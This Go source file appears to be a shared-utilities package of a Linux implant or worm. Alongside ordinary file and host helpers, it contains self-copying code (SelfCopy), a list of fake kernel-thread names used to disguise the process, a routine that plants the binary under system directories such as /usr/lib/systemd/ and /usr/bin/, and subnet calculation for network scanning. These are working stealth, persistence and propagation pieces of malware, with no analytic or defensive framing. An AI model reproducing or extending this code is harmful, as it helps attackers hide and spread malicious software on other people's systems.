package common

import (
	"crypto/rand"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

func GetHostname() string {
	h, err := os.Hostname()
	if err != nil {
		return "unknown"
	}
	return h
}

func GetPID() int { return os.Getpid() }

func GetCWD() string {
	d, err := os.Getwd()
	if err != nil {
		return "/tmp"
	}
	return d
}

func GetOS() string   { return runtime.GOOS }
func GetArch() string { return runtime.GOARCH }

func FileExists(path string) bool {
	_, err := os.Stat(path)
	return err == nil
}

func WriteFile(path string, data []byte, perm os.FileMode) error {
	return os.WriteFile(path, data, perm)
}

func ReadFile(path string) ([]byte, error) {
	return os.ReadFile(path)
}

func AppendFile(path string, data []byte) error {
	f, err := os.OpenFile(path, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return err
	}
	defer f.Close()
	_, err = f.Write(data)
	return err
}

func DeleteFile(path string) error { return os.Remove(path) }

func SelfPath() string {
	exe, err := os.Executable()
	if err != nil {
		return "/tmp/.tmp"
	}
	return exe
}

func SelfCopy(dst string) error {
	data, err := ReadFile(SelfPath())
	if err != nil {
		return err
	}
	return WriteFile(dst, data, 0755)
}

func RandomExeName() string {
	names := []string{
		"[kworker/u256:0]",
		"[kworker/0:0]",
		"[kworker/0:1H]",
		"[kworker/1:2]",
		"[kworker/u8:0]",
		"[jbd2/dm-0-8]",
		"[jbd2/sda1-8]",
		"[jbd2/sda2-8]",
		"[kthrotld/0]",
		"[kdevtmpfs]",
		"[btrfs-worker]",
		"[bioset]",
		"[kblockd]",
		"[ata_sff]",
		"[scsi_eh_0]",
		"[md_misc]",
		"[kswapd0]",
		"[ksoftirqd/0]",
		"[migration/0]",
		"[rcu_preempt]",
		"[irq/16-ahci]",
		"[xfsalloc]",
		"[xfs_mru_cache]",
		"[loop0]",
		"[nfsd]",
	}
	b := make([]byte, 1)
	rand.Read(b)
	return names[int(b[0])%len(names)]
}

func MasqueradePath() string {
	dirs := []string{
		"/usr/lib/systemd/",
		"/usr/lib/apt/",
		"/usr/bin/",
	}
	b := make([]byte, 1)
	rand.Read(b)
	base := dirs[int(b[0])%len(dirs)]
	os.MkdirAll(base, 0755)
	return filepath.Join(base, RandomExeName())
}

func Timestamp() string {
	return fmt.Sprintf("%d", time.Now().Unix())
}

func GetLocalIPs() []string {
	ifaces, err := net.Interfaces()
	if err != nil {
		return nil
	}
	var ips []string
	for _, ifi := range ifaces {
		addrs, err := ifi.Addrs()
		if err != nil {
			continue
		}
		for _, a := range addrs {
			if ipnet, ok := a.(*net.IPNet); ok && !ipnet.IP.IsLoopback() && ipnet.IP.To4() != nil {
				ips = append(ips, ipnet.IP.String())
			}
		}
	}
	return ips
}

// CIDRFromIP returns the CIDR for the interface that holds ip, using
// the real subnet mask instead of assuming /24. Falls back to /24 when
// the mask cannot be determined. Caps at /20 to avoid hour-long scans.
func CIDRFromIP(ip string) string {
	target := net.ParseIP(ip)
	if target == nil {
		return ""
	}
	ifaces, err := net.Interfaces()
	if err != nil {
		return fallbackCIDR(ip)
	}
	for _, ifi := range ifaces {
		addrs, err := ifi.Addrs()
		if err != nil {
			continue
		}
		for _, a := range addrs {
			if ipnet, ok := a.(*net.IPNet); ok && ipnet.IP.Equal(target) {
				ones, _ := ipnet.Mask.Size()
				if ones < 20 {
					ones = 20 // cap to avoid scanning 65k+ hosts
				}
				return fmt.Sprintf("%s/%d", ipnet.IP.Mask(ipnet.Mask).String(), ones)
			}
		}
	}
	return fallbackCIDR(ip)
}

func fallbackCIDR(ip string) string {
	parts := strings.Split(ip, ".")
	if len(parts) != 4 {
		return ""
	}
	return fmt.Sprintf("%s.%s.%s.0/24", parts[0], parts[1], parts[2])
}
